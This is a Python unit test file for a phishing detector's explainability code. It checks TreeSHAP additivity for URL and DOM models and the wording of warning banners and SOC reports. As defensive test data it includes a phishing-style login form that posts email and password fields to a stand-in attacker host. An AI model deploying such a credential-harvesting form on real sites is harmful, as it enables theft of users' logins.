"""Unit tests for TreeSHAP local attributions and deterministic XAI template formatters."""

import pytest

from core.schemas import ForensicReport, ModalityScores, Verdict, VerdictStatus, XAIExplanation
from services.tier1_models.url_engine import LexicalURLEngine
from services.tier2_sandbox.dom_scorer import DOMScorer
from services.tier2_sandbox.playwright_worker import extract_dom_indicators
from services.xai.template_formatter import format_soc_narrative, format_user_warning_banner
from services.xai.treeshap_engine import TreeSHAPEngine, summarize_top_shap_factors


def test_url_treeshap_additivity_matches_raw_margin():
    url_engine = LexicalURLEngine()
    xai = TreeSHAPEngine(url_model=url_engine)
    url = "https://secure-login.update-account.top/verify/session?id=12345"

    feats = url_engine.extract_features(url)
    shap_vals, base_margin = xai.explain_url_with_base(feats)

    assert set(shap_vals.keys()) == set(LexicalURLEngine.FEATURE_NAMES)
    raw_margin = float(
        url_engine._model.predict(
            [url_engine._features_to_vector(feats)], raw_score=True, num_threads=1
        )[0]
    )
    assert base_margin + sum(shap_vals.values()) == pytest.approx(raw_margin, abs=1e-3)


def test_dom_treeshap_additivity_matches_raw_margin():
    scorer = DOMScorer()
    if not scorer.is_loaded:
        pytest.skip("DOM LightGBM model not loaded")

    xai = TreeSHAPEngine(dom_model=scorer)
    html = """
    <html><head><title>Sign in</title></head><body>
      <form action="https://attacker.invalid/collect" method="post">
        <input type="email" name="email" />
        <input type="password" name="password" />
        <button type="submit">Login</button>
      </form>
    </body></html>
    """
    feats = extract_dom_indicators(html, "https://phish.example.net/login")
    shap_vals, base_margin = xai.explain_dom_with_base(feats)

    assert len(shap_vals) == len(scorer.FEATURE_NAMES)
    from services.tier2_sandbox.dom_scorer import dom_features_to_vector

    vec = dom_features_to_vector(feats, scorer._active_features)
    raw_margin = float(scorer._model.predict([vec], raw_score=True, num_threads=1)[0])
    assert base_margin + sum(shap_vals.values()) == pytest.approx(raw_margin, abs=1e-3)


def test_summarize_top_shap_factors_selects_positive_drivers():
    sample = {
        "suspicious_word_count": 2.95,
        "subdomain_depth": 0.72,
        "suspicious_tld_flag": -0.45,
        "query_length": 0.30,
    }
    factors = summarize_top_shap_factors(sample, top_k=2, positive_only=True)
    assert len(factors) == 2
    assert "suspicious_word_count" in factors[0]
    assert "subdomain_depth" in factors[1]


def test_formatters_handle_no_evidence_and_full_verdict():
    no_ev = Verdict(
        status=VerdictStatus.NO_EVIDENCE,
        p_fused=None,
        modality_scores=ModalityScores(modality_mask=[0, 0, 0]),
    )
    banner = format_user_warning_banner(no_ev)
    assert "UNASSESSED" in banner
    assert "safe" not in banner.lower() or "not treat it as verified safe" in banner.lower()

    full = Verdict(
        status=VerdictStatus.BLOCK,
        p_fused=0.9812,
        tier=2,
        scan_id="scan-abc",
        engine_status={"text": "onnx_int8", "url": "lgbm", "dom": "lgbm", "fusion": "meta_stacker:synthetic_paired"},
        reasons=["Webpage contains credential input field (<input type=password>)"],
        modality_scores=ModalityScores(p_email=0.97, p_url=0.95, p_dom=0.92),
        xai_explanation=XAIExplanation(
            summary="Top drivers",
            tabular_shap_values={"suspicious_word_count": 2.95, "has_password_input": 1.12, "char_entropy": -0.25},
            token_attentions=[{"token": "urgent", "attention": 0.42}],
            top_risk_factors=["Phishing-related keywords in URL (suspicious_word_count: +2.950)"],
        ),
        forensic_report=ForensicReport(
            originating_ip="198.51.100.7",
            campaign_cluster_id="cluster-42",
            related_campaign_urls=["https://attacker.invalid/login"],
        ),
    )
    user_banner = format_user_warning_banner(full)
    assert "WARNING" in user_banner
    assert "Phishing-related keywords in URL" in user_banner
    assert "2.950" not in user_banner  # internal float kept out of end-user banner

    md = format_soc_narrative(full)
    assert "## Dioptra Incident Triage — `BLOCK` (Tier 2)" in md
    assert "scan-abc" in md
    assert "`suspicious_word_count`" in md
    assert "`urgent`" in md
    assert "198.51.100.7" in md
    assert "cluster-42" in md
